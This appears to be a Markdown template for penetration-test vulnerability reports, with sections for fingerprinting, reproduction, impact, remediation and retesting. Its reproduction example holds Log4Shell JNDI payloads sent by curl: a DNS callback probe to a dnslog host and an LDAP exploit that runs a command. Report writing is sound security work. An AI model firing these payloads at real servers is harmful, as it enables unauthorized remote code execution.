---
title: Vulnerability Report Template
cve: none
severity: info
cvss: 0
product: Methodology
ports: any
keywords: report, template, cvss, remediation
verified: false
sources: Compiled from public sources (business logic / implementation / configuration flaw classes, no CVE; see references at end)
---

## Title

`<asset>: <component> <vuln name> (<CVE>) leads to <impact, e.g. unauthenticated RCE>`

## 1. Summary (within 3 lines)

- Impact: who can exploit it, what they get (unauthenticated / low-priv -> SYSTEM / domain admin).
- Conditions: exposure surface + version + preconditions (egress, NLA, debug).
- Conclusion: verified / not verified (state where it is blocked).

## 2. Asset and Fingerprint

| Item | Value |
|---|---|
| Target | `https://x.x.x.x:8443` |
| Component | `Apache Log4j2 2.14.1` (evidence: `jar` name / error stack) |
| Exposure surface | Internet / intranet / localhost only |
| Existing protection | WAF / reverse proxy / none |

## 3. Reproduction (minimal steps)

```bash
# 1) Version evidence
curl -sI https://target/ | grep -i '^server'

# 2) Probe (L2)
curl -s https://target/ -H 'User-Agent: ${jndi:dns://xxxx.dnslog.cn}'

# 3) Exploit (L3, note authorization)
curl -s https://target/ -H 'User-Agent: ${jndi:ldap://.../Basic/Command/base64/aWQ=}'
```

## 4. Evidence

- Raw request/response (code block, no screenshots).
- DNS/LDAP callback records, command output, timestamps.

## 5. Impact Analysis

- Data plane: which data is readable/writable (give example table names, file paths).
- Privilege plane: which layer can be reached (host / domain / cloud account).
- Lateral: which other assets the same credential can hit (list them).

## 6. Remediation Recommendations

1. Immediate: upgrade to `<fixed version>` (give the CVE fix version).
2. Mitigation (when immediate upgrade is not possible): close the entry point, WAF rules, network ACL, temporary config items.
3. Hardening: least privilege, log alerting rules (specific event IDs / fields).

## 7. Retest

- Retest commands (same set as Section 3).
- Retest result: `fixed / partially fixed / not fixed` (attach response diff).

## 8. Appendix

- Timeline, participants, cleanup records, reference links (NVD / vendor advisory / analysis articles).
